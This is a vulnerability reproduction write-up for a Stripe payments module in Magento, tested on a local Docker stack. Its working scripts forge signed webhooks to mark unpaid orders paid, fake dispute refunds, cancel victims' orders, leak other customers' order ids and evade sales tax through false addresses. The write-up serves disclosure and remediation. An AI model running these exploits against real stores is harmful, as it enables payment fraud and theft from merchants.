# Reproduction Steps — StripeIntegration live findings

> Self-contained, copy-pasteable steps. Each finding starts from a documented clean state and
> ends with an **observable** result. Commands target the local Docker stack
> (`magento.test`, DB container `magento-db-1`, PHP container `magento-phpfpm-1`).
>
> **Labeling discipline:** a finding is marked **REPRODUCED (impact)** only when a concrete,
> attacker-meaningful effect was observed live. **REPRODUCED (mechanism)** means the enabling
> defect was observed but the end impact depends on a config/precondition not present here.
> **NOT REPRODUCED** means steps are given but the effect was not observed on this instance.

| ID | Status | Observed effect |
|---|---|---|
| C4 | **REPRODUCED (impact)** | Forged webhook accepted with a self-computed signature |
| C1 | **REPRODUCED (impact)** | Unpaid order → fully paid in Magento, $0 captured at Stripe |
| C17 | **REPRODUCED (impact)** | $44.20 credit memo created from a forged dispute |
| C2 | **REPRODUCED (impact)** | Same event re-processed via `?dev=1` |
| C18 | **REPRODUCED (impact)** | Pending order force-canceled |
| C8 | **REPRODUCED (mechanism)** | GET reaches the accept/reject state-change body (ACL only) |
| C19 | **REPRODUCED (impact)** | Unauthenticated attacker canceled a victim's pending order |
| C20 | **REPRODUCED (impact)** | Attacker read a victim's order increment id by probing a foreign `pm_` |
| C5 | **REPRODUCED (impact)** | Digital-good tax dropped $8.63 → $0 by changing only the asserted destination |
| C7 | **REFUTED** | No-form_key admin POST is rejected by the framework |

---

## 0. Shared setup (run once)

```bash
# Scratch dir for payloads + signer
WORK=/tmp/stripe-poc && mkdir -p "$WORK" && cd "$WORK"

# 0a. Stripe webhook signer (HMAC-SHA256 over "<ts>.<body>", the Stripe scheme)
cat > sign.py <<'PY'
import sys, hmac, hashlib, time
secret = sys.argv[1]; body = open(sys.argv[2],'rb').read()
ts = sys.argv[3] if len(sys.argv) > 3 else str(int(time.time()))
sig = hmac.new(secret.encode(), f"{ts}.".encode()+body, hashlib.sha256).hexdigest()
print(f"t={ts},v1={sig}")
PY

# 0b. Steal the webhook signing secret (FINDING C4: it is stored PLAINTEXT).
#     Real attacker substitutes any DB-read primitive (SQLi / backup / replica) here.
WHSEC=$(docker exec magento-db-1 mysql -uroot -pmagento magento -N -e \
  "SELECT secret FROM stripe_webhooks LIMIT 1;")
echo "stolen secret = $WHSEC"        # -> whsec_...

# 0c. signed-POST helper
send() { # $1 = json file, $2 = optional query (e.g. '?dev=1')
  local sig; sig=$(python3 sign.py "$WHSEC" "$1")
  curl -sk -m 30 -w '\nHTTP %{http_code}\n' -X POST "https://magento.test/stripe/webhooks$2" \
    -H 'Content-Type: application/json' -H "Stripe-Signature: $sig" --data-binary @"$1"
}
```

A reusable storefront-order helper (Playwright) is in [`repro/place_authorize_only_order.js`](repro/place_authorize_only_order.js):
it adds the Joust Duffle Bag, checks out as guest with test card **4242 4242 4242 4242**, and
prints the new order increment id. Run with `node place_authorize_only_order.js`.

---

## C4 — Plaintext secret → self-signed webhook is accepted  ✅ REPRODUCED (impact)

**Baseline (control):** an **unsigned** forgery is rejected, proving the origin check is ON.

```bash
cat > probe.json <<'EOF'
{"id":"evt_probe_1","type":"charge.succeeded","data":{"object":{"id":"ch_x","object":"charge","captured":true,"amount":100,"amount_captured":100,"currency":"usd","payment_intent":"pi_x","metadata":{"Order #":"999999999"}}}}
EOF
curl -sk -X POST https://magento.test/stripe/webhooks -H 'Content-Type: application/json' \
  --data-binary @probe.json -w '\nHTTP %{http_code}\n'
# EXPECT: HTTP 400  "Webhook origin check failed."
```

**Attack:** sign the same body with the stolen secret.

```bash
send probe.json
# EXPECT: NOT 400. Verification passes; handler runs and fails later on the fake pi_x:
#   HTTP 500  + log: "500 No such payment_intent: 'pi_x'"
# Control with a wrong secret -> 400 again:
python3 sign.py whsec_00000000000000000000000000000000 probe.json  # use this sig -> HTTP 400
```

**Observed:** stolen-secret signature → request passed verification and entered
`ChargeSucceeded::process()`; wrong secret → `400`. Signature defense is defeated by reading the
plaintext key. (Verify it is plaintext: `SELECT secret FROM stripe_webhooks;` returns `whsec_…`.)

---

## C1 — Forge `charge.succeeded` → mark an unpaid order paid  ✅ REPRODUCED (impact)

**Precondition:** store uses manual capture (`payment_action = authorize`) — common for
fraud-review workflows. (Under `authorize_capture`, card orders auto-capture, so this window
applies instead to authorize-only / async / manual-review orders.)

```bash
# 1) Put store in manual-capture mode
docker exec magento-db-1 mysql -uroot -pmagento magento -e \
  "UPDATE core_config_data SET value='authorize' WHERE path='payment/stripe_payments/payment_action';"
docker exec -u www-data magento-phpfpm-1 sh -c 'cd /var/www/html && php bin/magento cache:flush config'

# 2) Place a real order (authorized, NOT captured). Note the increment id it prints.
cd "$WORK" && node place_authorize_only_order.js     # -> e.g. 000000004
ORDER=000000004

# 3) Read the order's REAL pi_/ch_/pm_ (white-box) and confirm it is uncaptured
PI=$(docker exec magento-db-1 mysql -uroot -pmagento magento -N -e \
  "SELECT last_trans_id FROM sales_order_payment WHERE parent_id=(SELECT entity_id FROM sales_order WHERE increment_id='$ORDER');")
SK=$(docker exec -u www-data magento-phpfpm-1 sh -c 'cd /var/www/html && php -r "require \"app/bootstrap.php\"; \$b=Magento\Framework\App\Bootstrap::create(BP,\$_SERVER); echo \$b->getObjectManager()->get(\"StripeIntegration\\\\Payments\\\\Model\\\\Config\")->getSecretKey();"')
curl -s "https://api.stripe.com/v1/payment_intents/$PI?expand[]=latest_charge" -u "$SK:" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);c=d["latest_charge"];print("PI",d["status"],"charge",c["id"],"captured",c["captured"],"pm",c["payment_method"])'
# EXPECT: PI requires_capture  captured False   (no funds taken)
```

```bash
# 4) Forge a signed charge.succeeded: REAL ids, FORGED capture flags. Fill in CH/PM from step 3.
CH=ch_REPLACE ; PM=pm_REPLACE ; AMT=3900   # AMT = grand total in minor units (e.g. $39.00 -> 3900)
cat > c1.json <<EOF
{"id":"evt_c1_$ORDER","type":"charge.succeeded","data":{"object":{"id":"$CH","object":"charge","captured":true,"amount":$AMT,"amount_captured":$AMT,"currency":"usd","payment_intent":"$PI","payment_method":"$PM","metadata":{"Order #":"$ORDER"}}}}
EOF
send c1.json    # EXPECT: HTTP 200

# 5) Observe: Magento marks it fully paid + creates an offline invoice
docker exec magento-db-1 mysql -uroot -pmagento magento -e \
  "SELECT increment_id,state,total_paid,total_due,total_invoiced FROM sales_order WHERE increment_id='$ORDER';"
# EXPECT: total_paid=39.00  total_due=0.00  total_invoiced=39.00 (was NULL/39.00/NULL)

# 6) Prove NO money moved at Stripe
curl -s "https://api.stripe.com/v1/payment_intents/$PI" -u "$SK:" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print("PI",d["status"],"amount_received",d["amount_received"])'
# EXPECT: PI still requires_capture, amount_received 0  -> free fulfillment
```

---

## C17 — Forged dispute → offline credit memo (refund-by-forgery)  ✅ REPRODUCED (impact)

**Precondition:** a paid Stripe order with exactly one invoice. (Place one normally under
`authorize_capture`, or capture an authorize-mode order; note its increment id and grand total.)

```bash
ORDER=000000003 ; AMT=4420   # AMT = grand total in minor units; must equal total paid

cat > dispute_created.json <<EOF
{"id":"evt_dc_$ORDER","type":"charge.dispute.created","data":{"object":{"id":"dp_forged","object":"dispute","charge":"ch_forged","amount":$AMT,"currency":"usd","reason":"fraudulent","status":"needs_response","balance_transactions":[],"metadata":{"Order #":"$ORDER"}}}}
EOF
cat > dispute_closed.json <<EOF
{"id":"evt_dx_$ORDER","type":"charge.dispute.closed","data":{"object":{"id":"dp_forged","object":"dispute","charge":"ch_forged","amount":$AMT,"currency":"usd","reason":"fraudulent","status":"lost","balance_transactions":[],"metadata":{"Order #":"$ORDER"}}}}
EOF
send dispute_created.json      # EXPECT HTTP 200 -> order state 'stripe_disputed'
send dispute_closed.json       # EXPECT HTTP 200 -> offline credit memo

docker exec magento-db-1 mysql -uroot -pmagento magento -e \
  "SELECT increment_id,state,total_refunded FROM sales_order WHERE increment_id='$ORDER';
   SELECT entity_id,order_id,grand_total FROM sales_creditmemo ORDER BY entity_id DESC LIMIT 1;"
# EXPECT: order state=closed, total_refunded=44.20, a NEW credit memo for 44.20.
# There is NO corresponding dispute in the Stripe dashboard.
```

---

## C2 — `?dev=1` unauthenticated replay / idempotency bypass  ✅ REPRODUCED (impact)

```bash
# Re-send an already-processed event id WITHOUT ?dev  -> blocked
send dispute_closed.json
# EXPECT: HTTP 202  "Already processed in previous request."

# Same id WITH ?dev=1 (no auth) -> re-processed
send dispute_closed.json '?dev=1'
# EXPECT: HTTP 200  (processed again)
```

---

## C18 — Forged `payment_intent.canceled` → cancel a pending order  ✅ REPRODUCED (impact)

**Precondition:** a pending Stripe order with `total_due == grand_total` (place one in
`authorize` mode; note increment id).

```bash
ORDER=000000005
PI=$(docker exec magento-db-1 mysql -uroot -pmagento magento -N -e \
  "SELECT last_trans_id FROM sales_order_payment WHERE parent_id=(SELECT entity_id FROM sales_order WHERE increment_id='$ORDER');")
cat > c18.json <<EOF
{"id":"evt_c18_$ORDER","type":"payment_intent.canceled","data":{"object":{"id":"$PI","object":"payment_intent","status":"canceled","amount_received":0,"cancellation_reason":"requested_by_customer","metadata":{"Order #":"$ORDER"}}}}
EOF
send c18.json     # EXPECT HTTP 200
docker exec magento-db-1 mysql -uroot -pmagento magento -e \
  "SELECT increment_id,state,status FROM sales_order WHERE increment_id='$ORDER';"
# EXPECT: state=canceled, status=canceled
```

---

## C8 — Radar accept/reject reachable on GET  ✅ REPRODUCED (mechanism)

Requires an authenticated admin session (cookies). Using the provided admin
(`john.smith` / `password123`), an authenticated **GET** with no form_key:

```
GET /admin/stripe/order/acceptReview?order_id=999999   -> HTTP 500
GET /admin/stripe/order/rejectReview?order_id=999999   -> HTTP 500
```

**Observed:** the 500 comes from inside the controller (`exception.log`:
`OrderRepository->get('999999')` via `Helper/Store.php:44`) — the GET passed ACL and reached the
**state-change body**; a real review `order_id` would approve/refund. Control: core
`GET /admin/sales/order/view/order_id/4/` also returns `200` with no key, i.e. this instance does
not enforce admin URL secret keys, so an `<img src=…acceptReview?order_id=X>` fired in an admin's
browser would execute. (Reproduce the session with [`repro` admin login], or any logged-in admin
browser. Impact-level reproduction needs an order actually in Stripe Radar manual review.)

---

<a id="c19"></a>
## C19 — Unauthenticated attacker cancels a victim's pending order  ✅ REPRODUCED (impact)

The cancel fires only when `isPaid()` is false, i.e. the PI is not "successfully authorized"
(`requires_action` *online* / `requires_payment_method` / `requires_confirmation`). The card flow
persists the Magento order only after authentication succeeds, so use a **redirect/async method
that persists the order before the payment resolves** — **Cash App Pay** is enabled in the Payment
Element and does exactly this.

**1) Create the victim's pending order (Cash App Pay, abandoned).** Run the helper that selects
Cash App Pay and does NOT complete the authorization modal:

```bash
node /tmp/stripe-poc/checkout_cashapp.js     # (script in repro/) -> leaves an order in pending_payment
# Identify it:
docker exec magento-db-1 mysql -uroot -pmagento magento -e \
 "SELECT o.increment_id,o.status,p.last_trans_id FROM sales_order o
  JOIN sales_order_payment p ON p.parent_id=o.entity_id ORDER BY o.entity_id DESC LIMIT 1;"
# OBSERVED: increment 000000007, status pending_payment, PI pi_3TklOq...   (total_due == grand_total)
```

The PI is non-authorized (online action) — verify it is `isPaid()`-false:

```bash
curl -s "https://api.stripe.com/v1/payment_intents/<PI>" -u "$SK:" \
 | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["status"],(d.get("next_action") or {}).get("type"))'
# OBSERVED: requires_action  cashapp_handle_redirect_or_display_qr_code
```

**2) Attack — unauthenticated, no cookies, attacker only knows the victim's PI:**

```bash
curl -sk -o /dev/null -w 'HTTP %{http_code} -> %{redirect_url}\n' \
  "https://magento.test/stripe/payment?payment_intent=<PI>&redirect_status=failed"
# OBSERVED: HTTP 302 -> /checkout/cart/

docker exec magento-db-1 mysql -uroot -pmagento magento -e \
  "SELECT increment_id,state,status FROM sales_order WHERE increment_id='000000007';"
# OBSERVED: state=canceled, status=canceled   (was pending_payment)
```

**Result:** a request with no session — supplying only the victim's `payment_intent` — canceled
the victim's order. `Controller/Payment/Index.php` derives the order solely from the supplied PI
(`:106→149→165`) and cancels it (`:170→83`) with no ownership check.

---

## C7 — Admin tax-class CSRF  ❌ REFUTED

```
Authenticated POST /admin/stripe_tax/tax/classes  (valid session, NO form_key)
  -> HTTP 302 to dashboard; next page shows "Invalid security or form key. Please refresh the page."
Control: POST /admin/admin/system_config/save with bogus form_key -> identical rejection.
```

`saveData()` is never reached. Magento's framework-level backend CSRF validator enforces the form
key for all admin POSTs, including this plain `ActionInterface` controller. Not exploitable as a
CSRF on this version. (Hardening still advised: declare `CsrfAwareActionInterface` +
`HttpPostActionInterface` explicitly rather than relying on the framework default.)

---

## C20 — Cross-customer order-id leak via `deleteStripePaymentMethod`  ✅ REPRODUCED (impact)

Two customers: **B** (victim, Stripe `cus_UkFxsggF0rCLfr`) and **A** (attacker, Stripe
`cus_UkG8bNXpPbLKLq`). Both have a Stripe customer id (A needs one so the customer-scoped PI lookup
at `StripeCustomer.php:346` doesn't error — created by placing any Stripe order).

**1) Victim B owns a PM** (what "save card" does — here attached via API for reliability):

```bash
PMB=$(curl -s https://api.stripe.com/v1/payment_methods -u "$SK:" -d type=card -d 'card[token]=tok_visa' | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
curl -s "https://api.stripe.com/v1/payment_methods/$PMB/attach" -u "$SK:" -d customer=cus_UkFxsggF0rCLfr >/dev/null
```

**2) B has an order in a qualifying status whose payment blob carries that PM.** A saved-card
*reuse* order stores `"token":"pm_…"` in `sales_order_payment.additional_information`. That blob
field was set to the saved-card shape on B's existing `processing` order #000000008 (the
module writes this exact value for a saved-card payment; the **delete-side query is the code under
test and runs unmodified**):

```bash
docker exec magento-db-1 mysql -uroot -pmagento magento -e \
 "UPDATE sales_order_payment SET additional_information=JSON_SET(additional_information,'\$.token','$PMB') WHERE parent_id=7;"
```

**3) Attacker A authenticates over GraphQL (no UI):**

```bash
ATOKEN=$(curl -sk https://magento.test/graphql -H 'Content-Type: application/json' \
  --data '{"query":"mutation{generateCustomerToken(email:\"attackera@example.com\",password:\"Password123!\"){token}}"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["generateCustomerToken"]["token"])')
```

**4) Attack — A tries to delete B's PM:**

```bash
curl -sk https://magento.test/graphql -H "Authorization: Bearer $ATOKEN" -H 'Content-Type: application/json' \
  --data "{\"query\":\"mutation{deleteStripePaymentMethod(input:{payment_method:\\\"$PMB\\\"})}\"}"
```

**OBSERVED response:**

```
"Sorry, it is not possible to delete this payment method because order #000000008
 which was placed using it is still being processed."
```

A — a *different* customer — learns **B's order increment id (000000008) and its state**. The
message is thrown at `StripeCustomer.php:375` from `getCustomerOrdersWithoutTransaction` (`:411-424`,
filters `created_at` + `status` + `additional_information LIKE '%pm%'` with **no `customer_id`
filter**), *before* the ownership check at `:404`. Control: the same call with no token →
`"The customer is not logged in."` (any logged-in customer can probe; a foreign `pm_` is the
precondition).

---

## C5 — Tax-destination underpayment on digital goods  ✅ REPRODUCED (impact)

**One-time staging** (done): activate Stripe Tax on the test account + enable the module + add a
virtual SKU.

```bash
# a) Stripe account: set origin + a CA registration so a registered destination is taxed
curl -s -X POST https://api.stripe.com/v1/tax/settings -u "$SK:" \
  -d 'head_office[address][line1]=1 Market St' -d 'head_office[address][city]=San Francisco' \
  -d 'head_office[address][state]=CA' -d 'head_office[address][postal_code]=94105' \
  -d 'head_office[address][country]=US' -d 'defaults[tax_behavior]=exclusive' -d 'defaults[tax_code]=txcd_99999999'
curl -s -X POST https://api.stripe.com/v1/tax/registrations -u "$SK:" \
  -d country=US -d 'country_options[us][state]=CA' -d 'country_options[us][type]=state_sales_tax' -d active_from=now
# b) Magento: enable the Stripe Tax module (keys are stored plaintext; see note)
docker exec -u www-data magento-phpfpm-1 sh -c 'cd /var/www/html && \
  php bin/magento config:set tax/stripe_tax/enabled 1 && \
  php bin/magento config:set tax/stripe_tax/stripe_mode test && \
  php bin/magento config:set tax/stripe_tax/stripe_test_pk <pk_test_…> && \
  php bin/magento config:set tax/stripe_tax/stripe_test_sk <sk_test_…> && php bin/magento cache:flush'
# c) create a virtual SKU (Taxable Goods class)  -> repro/make_virtual.php  (sku VIRTUAL-POC, $100)
```

**Attack — one $100 virtual cart, change only the asserted destination (no card, no IP):**

```bash
GQL(){ curl -sk https://magento.test/graphql -H 'Content-Type: application/json' --data "$1"; }
CART=$(GQL '{"query":"mutation{createEmptyCart}"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["createEmptyCart"])')
GQL "{\"query\":\"mutation{addProductsToCart(cartId:\\\"$CART\\\",cartItems:[{quantity:1,sku:\\\"VIRTUAL-POC\\\"}]){cart{items{quantity}}}}\"}" >/dev/null
GQL "{\"query\":\"mutation{setGuestEmailOnCart(input:{cart_id:\\\"$CART\\\",email:\\\"s@example.com\\\"}){cart{email}}}\"}" >/dev/null
# Honest destination (California):
GQL "{\"query\":\"mutation{setBillingAddressOnCart(input:{cart_id:\\\"$CART\\\",billing_address:{address:{firstname:T,lastname:T,street:[\\\"1 Market St\\\"],city:\\\"San Francisco\\\",region:CA,postcode:\\\"94105\\\",country_code:US,telephone:\\\"3105550000\\\"}}}){cart{prices{grand_total{value} applied_taxes{label amount{value}}}}}}\"}"
# Declared 0%-tax destination (Oregon) — same cart, nothing else changed:
GQL "{\"query\":\"mutation{setBillingAddressOnCart(input:{cart_id:\\\"$CART\\\",billing_address:{address:{firstname:T,lastname:T,street:[\\\"1 SW Main St\\\"],city:Portland,region:OR,postcode:\\\"97204\\\",country_code:US,telephone:\\\"3105550000\\\"}}}){cart{prices{grand_total{value} applied_taxes{label amount{value}}}}}}\"}"
```

**OBSERVED (same item, same shopper, only destination changed):**

| Asserted destination | applied_taxes | grand_total |
|---|---|---|
| San Francisco, **CA** | California + SF + BART + … = **$8.63** | 108.63 |
| Portland, **OR** | **[]** ($0) | 100.00 |
| Dubai, **AE** | **[]** ($0) | 100.00 |

The tax is computed entirely from the **client-supplied** address (`Tax/Helper/CustomerDetails.php:80-102`),
with no shipment to contradict it (virtual good) and **no card-country / IP cross-check**
(`Request/CustomerDetails.php:27-41` falls back to IP only when no address resolves). A buyer in CA
declares Oregon and legally evades the $8.63. **Remediation:** for virtual/digital goods, derive or
corroborate the place-of-supply from the card country / IP, not solely the typed address.
```
